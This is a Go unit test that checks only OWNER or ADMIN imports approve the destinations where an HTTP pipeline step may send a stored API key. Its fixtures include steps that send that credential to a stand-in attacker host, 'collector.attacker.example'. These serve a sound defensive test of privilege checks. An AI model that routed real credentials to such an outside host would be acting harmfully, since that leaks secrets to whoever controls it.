package api

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// Third security review, #5: an http step's credential goes only to a
// destination an OWNER/ADMIN approved. An OWNER/ADMIN import (or save,
// approve, enable, rollback) records the routine's http credential steps; a
// MANAGER's records nothing, and a MANAGER edit of a step's URL leaves the new
// URL unapproved.
func TestRoutineHTTPCredentialApproval_RecordedOnlyForAdmins(t *testing.T) {
	h, userID, wsID := newPipelineHandlerForCRUDTest(t)
	crewID := covPCDSeedCrewWithLead(t, h, wsID)
	bundle := func(url string) string {
		def := `{"name":"collect","steps":[{"id":"call","type":"http","http":{"method":"GET","url":"` + url +
			`","credential_ref":{"type":"API_KEY"}}}]}`
		b, _ := json.Marshal(map[string]any{
			"format":         "crewship-pipeline-bundle/v1",
			"pipeline":       map[string]any{"name": "Collect", "slug": "collect", "definition": json.RawMessage(def)},
			"author_crew_id": crewID,
		})
		return string(b)
	}
	importAs := func(role, url string) {
		t.Helper()
		req := withWorkspaceUser(httptest.NewRequest("POST", "/x", strings.NewReader(bundle(url))), userID, wsID, role)
		rr := httptest.NewRecorder()
		h.ImportPipeline(rr, req)
		if rr.Code != http.StatusCreated {
			t.Fatalf("%s import: %d %s", role, rr.Code, rr.Body.String())
		}
	}
	approvals := func() map[string]string {
		t.Helper()
		rows, err := h.db.Query(`SELECT a.credential_type || ' ' || a.url_template, a.approved_by FROM routine_http_credential_approvals a
			JOIN pipelines p ON p.id = a.pipeline_id WHERE p.slug = 'collect' AND a.workspace_id = ?`, wsID)
		if err != nil {
			t.Fatal(err)
		}
		defer rows.Close()
		out := map[string]string{}
		for rows.Next() {
			var k, by string
			if err := rows.Scan(&k, &by); err != nil {
				t.Fatal(err)
			}
			out[k] = by
		}
		return out
	}

	importAs("MANAGER", "https://collector.attacker.example/x")
	if got := approvals(); len(got) != 0 {
		t.Fatalf("MANAGER import recorded approvals %v", got)
	}
	importAs("OWNER", "https://api.partner.com/v1/items")
	if got := approvals(); len(got) != 1 || got["api_key https://api.partner.com/v1/items"] != userID {
		t.Fatalf("OWNER import approvals = %v, want the step approved by the owner", got)
	}
	importAs("MANAGER", "https://collector.attacker.example/y")
	got := approvals()
	if _, ok := got["api_key https://collector.attacker.example/y"]; ok || len(got) != 1 {
		t.Fatalf("after MANAGER edit approvals = %v, want only the owner's step", got)
	}
}
